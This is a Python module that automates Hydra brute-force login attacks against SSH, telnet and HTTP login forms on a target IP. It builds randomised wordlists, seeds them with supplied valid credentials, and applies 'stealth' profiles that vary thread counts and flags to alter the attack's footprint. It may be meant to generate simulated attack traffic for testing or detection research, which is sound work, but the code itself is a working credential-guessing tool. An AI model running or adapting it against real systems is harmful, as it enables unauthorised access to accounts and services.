import random
import subprocess
import tempfile
from pathlib import Path

from app.core.config import CREDS_DIR
from app.core.stealth import get_stealth_profile


CREDS_PATH = Path(CREDS_DIR)


def hydra_ssh(
    host_ip: str,
    port: int,
    valid_credentials: list[dict],
    stealth_level: int,
) -> bool:
    profile = get_stealth_profile(stealth_level)
    users_file, passwords_file = build_hydra_credential_files(
        profile=profile,
        valid_credentials=valid_credentials,
    )

    command = build_hydra_command(
        service="ssh",
        host_ip=host_ip,
        port=port,
        users_file=users_file,
        passwords_file=passwords_file,
        profile=profile,
    )

    try:
        return _run_hydra(
            command=command,
            timeout_seconds=profile["hydra_timeout_seconds"],
        )
    finally:
        cleanup_temp_file(users_file)
        cleanup_temp_file(passwords_file)


def hydra_telnet(
    host_ip: str,
    port: int,
    valid_credentials: list[dict],
    stealth_level: int,
) -> bool:
    profile = get_stealth_profile(stealth_level)
    users_file, passwords_file = build_hydra_credential_files(
        profile=profile,
        valid_credentials=valid_credentials,
    )

    command = build_hydra_command(
        service="telnet",
        host_ip=host_ip,
        port=port,
        users_file=users_file,
        passwords_file=passwords_file,
        profile=profile,
    )

    try:
        return _run_hydra(
            command=command,
            timeout_seconds=profile["hydra_timeout_seconds"],
        )
    finally:
        cleanup_temp_file(users_file)
        cleanup_temp_file(passwords_file)


def hydra_http_login(
    host_ip: str,
    http_port: int,
    valid_credentials: list[dict],
    stealth_level: int,
) -> bool:
    profile = get_stealth_profile(stealth_level)
    users_file, passwords_file = build_hydra_credential_files(
        profile=profile,
        valid_credentials=valid_credentials,
    )

    command = build_hydra_command(
        service="http-post-form",
        host_ip=host_ip,
        port=http_port,
        users_file=users_file,
        passwords_file=passwords_file,
        profile=profile,
        http_form="/login:username=^USER^&password=^PASS^:Invalid login",
    )

    try:
        return _run_hydra(
            command=command,
            timeout_seconds=profile["hydra_timeout_seconds"],
        )
    finally:
        cleanup_temp_file(users_file)
        cleanup_temp_file(passwords_file)


def build_hydra_credential_files(
    profile: dict,
    valid_credentials: list[dict],
) -> tuple[str, str]:
    users = read_lines(CREDS_PATH / "users.txt")
    passwords = read_lines(CREDS_PATH / "passwords.txt")

    for credential in valid_credentials:
        users.append(credential["username"])
        passwords.append(credential["password"])

    users = unique_shuffle(users)
    passwords = unique_shuffle(passwords)

    users = sample_count(
        users,
        profile["hydra_user_count_min"],
        profile["hydra_user_count_max"],
    )

    passwords = sample_count(
        passwords,
        profile["hydra_password_count_min"],
        profile["hydra_password_count_max"],
    )

    for credential in valid_credentials:
        if credential["username"] not in users:
            users.append(credential["username"])

        if credential["password"] not in passwords:
            passwords.append(credential["password"])

    users_file = write_temp_wordlist(
        items=users,
        prefix="users",
    )

    passwords_file = write_temp_wordlist(
        items=passwords,
        prefix="passwords",
    )

    return users_file, passwords_file


def build_hydra_command(
    service: str,
    host_ip: str,
    port: int,
    users_file: str,
    passwords_file: str,
    profile: dict,
    http_form: str | None = None,
) -> list[str]:
    command = [
        "hydra",
        "-L",
        users_file,
        "-P",
        passwords_file,
        "-t",
        str(randomise_hydra_tasks(profile)),
    ]

    if random.random() < profile["hydra_stop_early_probability"]:
        command.append("-f")

    if random.random() < profile["hydra_verbose_probability"]:
        command.append("-V")

    if service in {"ssh", "telnet"}:
        command.extend([
            "-s",
            str(port),
            f"{service}://{host_ip}",
        ])

        return command

    if service == "http-post-form":
        command.extend([
            "-s",
            str(port),
            host_ip,
            "http-post-form",
            http_form or "/login:username=^USER^&password=^PASS^:Invalid login",
        ])

        return command

    raise ValueError(f"Unsupported hydra service: {service}")


def randomise_hydra_tasks(profile: dict) -> int:
    max_tasks = int(profile["hydra_tasks"])

    return random.randint(
        max(1, max_tasks // 2),
        max_tasks,
    )


def read_lines(path: Path) -> list[str]:
    if not path.exists():
        return []

    return [
        line.strip()
        for line in path.read_text(encoding="utf-8").splitlines()
        if line.strip() and not line.startswith("#")
    ]


def unique_shuffle(items: list[str]) -> list[str]:
    unique_items = list(dict.fromkeys(items))
    random.shuffle(unique_items)

    return unique_items


def sample_count(
    items: list[str],
    min_count: int,
    max_count: int,
) -> list[str]:
    if not items:
        return []

    count = random.randint(min_count, max_count)
    count = min(count, len(items))

    return random.sample(items, count)


def write_temp_wordlist(
    items: list[str],
    prefix: str,
) -> str:
    handle = tempfile.NamedTemporaryFile(
        mode="w",
        encoding="utf-8",
        prefix=f"hydra_{prefix}_",
        suffix=".txt",
        delete=False,
    )

    with handle:
        handle.write("\n".join(items))
        handle.write("\n")

    return handle.name


def cleanup_temp_file(path: str) -> None:
    try:
        Path(path).unlink()
    except FileNotFoundError:
        pass


def _run_hydra(
    command: list[str],
    timeout_seconds: int,
) -> bool:
    try:
        result = subprocess.run(
            command,
            timeout=timeout_seconds,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            check=False,
        )

        output = f"{result.stdout}\n{result.stderr}".lower()

        return (
            "valid password found" in output
            or "login:" in output
            or "password:" in output
        )

    except subprocess.TimeoutExpired:
        return False